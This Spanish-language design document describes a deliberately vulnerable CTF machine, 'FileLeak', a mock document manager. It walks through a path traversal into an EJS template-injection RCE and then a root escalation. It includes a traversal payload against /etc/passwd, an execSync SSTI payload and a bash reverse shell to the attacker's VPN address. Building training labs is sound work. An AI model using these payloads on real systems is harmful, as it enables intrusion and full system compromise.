# Máquina Vulnerable 2 — FileLeak

## 1. Descripción general

FileLeak es la segunda máquina vulnerable del motor de laboratorios de DominioHackCTF, clasificada en dificultad **Easy–Medium**. Simula un gestor documental corporativo interno ("DocuAndes") mal asegurado. A diferencia de VulneraWeb (máquina 1, cadena SQLi → LFI → consola admin), FileLeak gira en torno a la familia **Path Traversal / Local File Inclusion**, pero esta vez la inclusión de archivos **desemboca en ejecución remota de código (RCE)**: el usuario debe encadenar la lectura arbitraria de archivos con una inclusión interpretada por un motor de plantillas para **ejecutar código, entablar una reverse shell** y, desde ahí, escalar a root.

La máquina se distribuye como imagen Docker autocontenida, bajo el mismo modelo "llegar y levantar" del resto del motor de laboratorios.

## 2. Objetivos de aprendizaje

| Categoría | Concepto que se evalúa |
|---|---|
| Path Traversal | Manipulación de un parámetro de nombre de archivo para leer archivos fuera del directorio autorizado (`../user.txt`, `/etc/passwd`, código fuente) |
| Local File Inclusion → RCE | Pasar de "leer un archivo" a "ejecutar código": inclusión de un archivo **controlado por el atacante** en un motor de plantillas (SSTI) para lograr ejecución remota |
| Reverse shell | Establecer una shell interactiva desde el contenedor hacia el equipo del atacante (a través del túnel VPN) |
| Escalada de privilegios | Abuso de una tarea de mantenimiento mal configurada que corre como root para pasar de usuario de servicio a root |

## 3. Stack técnico

- **Servidor web / backend:** Node.js + Express, con el motor de plantillas **EJS** (vector del SSTI). Elegido para diversificar el stack respecto a VulneraWeb (PHP) y practicar RCE en entornos JavaScript.
- **Usuario del servicio:** la aplicación corre como un usuario sin privilegios (`appuser`), no como root.
- **Sistema base:** Debian slim (imagen `node:20-bookworm-slim`).
- **Aislamiento de ejecución:** contenedor Docker bajo gVisor (`runsc`).
- **Persistencia:** sin persistencia entre reinicios, conforme al modelo de auto-expiración del motor.

## 4. Superficie de ataque y cadena de explotación

### 4.1 Punto de entrada 1 — Path Traversal en la descarga de reportes

- `GET /download?file=reporte_octubre_2025.txt` sirve archivos desde un directorio de reportes **sin normalizar ni validar** la ruta.
- Manipulable con secuencias de traversal (`../user.txt`, `../../../../etc/passwd`, variantes URL-encoded `%2e%2e%2f`) para leer archivos arbitrarios **con los permisos del usuario del servicio** (`appuser`).
- Resultados:
  - **`user.txt`** (flag de usuario), fuera del directorio de reportes.
  - **Código fuente** del backend (`../server.js`): revela dos endpoints no enlazados en la interfaz — un visor de plantillas (`/templates/preview`) y un guardado de notas (`/notes`) — que son la llave del RCE.
  - `../.env`: credenciales de un servicio secundario (contexto/pista).
- Nota: al correr `appuser` sin privilegios, el traversal **no** puede leer archivos de root (p. ej. `/root/root.txt`, permisos `600`). Para eso hace falta el RCE + escalada.

### 4.2 Punto de entrada 2 — LFI → SSTI → RCE (motor de plantillas)

- `GET /templates/preview?name=bienvenida` carga un archivo de plantilla y lo **interpreta con EJS** (no solo lo devuelve como texto), insertando el resultado en la respuesta.
- `POST /notes` guarda una "nota interna" con el contenido que envía el usuario en un archivo bajo `data/notes/`.
- **Encadenamiento (el núcleo de la máquina):**
  1. El atacante guarda una nota cuyo contenido es una plantilla EJS maliciosa (SSTI), p. ej. `<%= process.mainModule.require('child_process').execSync('id') %>`.
  2. Apunta el visor a esa nota con traversal: `GET /templates/preview?name=../data/notes/<id>`.
  3. EJS **ejecuta** el payload → **RCE como `appuser`**.
- Con RCE, el atacante entabla una **reverse shell** hacia su IP de la VPN (el diseño de red permite lab → usuario, ver POC_RED): `bash -i >& /dev/tcp/<ip_vpn>/<puerto> 0>&1`.

### 4.3 Escalada de privilegios — tarea de mantenimiento como root

- Ya con shell como `appuser`, la enumeración revela un **worker de mantenimiento que corre como root** y ejecuta periódicamente los scripts que aparezcan en `tasks/` (directorio **escribible por `appuser`**) — antipatrón de "tarea privilegiada mal controlada".
- El atacante deja un script en `tasks/` (p. ej. `cat /root/root.txt`, o una reverse shell como root). El worker lo ejecuta **como root** → lectura de `/root/root.txt`.

## 5. Flags

| Flag | Punto de obtención | Nivel de acceso demostrado |
|---|---|---|
| `user.txt` | Path Traversal en `/download` (`../user.txt`) | Lectura arbitraria de archivos como usuario del servicio |
| `root.txt` | RCE (SSTI en `/templates/preview` + `/notes`) → shell → escalada vía el worker root → `/root/root.txt` | Ejecución de código y compromiso total del contenedor (root) |

> A diferencia de la primera idea de esta máquina (que terminaba en fuga de secretos sin RCE), FileLeak **sí culmina en ejecución de código y shell**: la LFI es el medio para lograr RCE, no un fin en sí mismo.

## 6. Flujo de resolución esperado (resumen)

1. Reconocimiento: la portada lista reportes descargables vía `/download?file=`.
2. **Path Traversal** en `/download`: `../../../../etc/passwd` (confirma), `../user.txt` (**flag user**), `../server.js` (revela `/templates/preview` y `/notes`).
3. **SSTI/RCE**: guardar una nota con payload EJS (`POST /notes`) y renderizarla vía `/templates/preview?name=../data/notes/<id>` → ejecución de código como `appuser`.
4. **Reverse shell** hacia la IP VPN del atacante.
5. **Escalada**: dejar un script en el directorio `tasks/` que procesa el worker root → ejecución como root → **flag root** (`/root/root.txt`).

## 7. Consideraciones de diseño

- La LFI/Path Traversal es el hilo conductor, pero el objetivo pedagógico es **convertir lectura de archivos en ejecución de código** (LFI→SSTI→RCE), un salto que VulneraWeb no cubre.
- El RCE exige **reverse shell** porque el contenedor no publica puertos: se llega por VPN y la red del lab permite el tráfico lab → usuario (reverse shells), como valida POC_RED.
- La escalada final evita `sudo`/setuid (gVisor no honra el bit setuid, ver HALLAZGOS H-12): usa un worker que corre como root y ejecuta scripts de un directorio escribible por el usuario del servicio.
- El segundo endpoint (`/templates/preview`) y `/notes` no están enlazados en la UI: el usuario infiere su existencia leyendo el código fuente filtrado por el path traversal, reforzando el reconocimiento progresivo.
- La aplicación corre como usuario sin privilegios para que el path traversal por sí solo **no** alcance la flag de root: así la máquina obliga a lograr el RCE y la escalada, no solo a leer archivos.
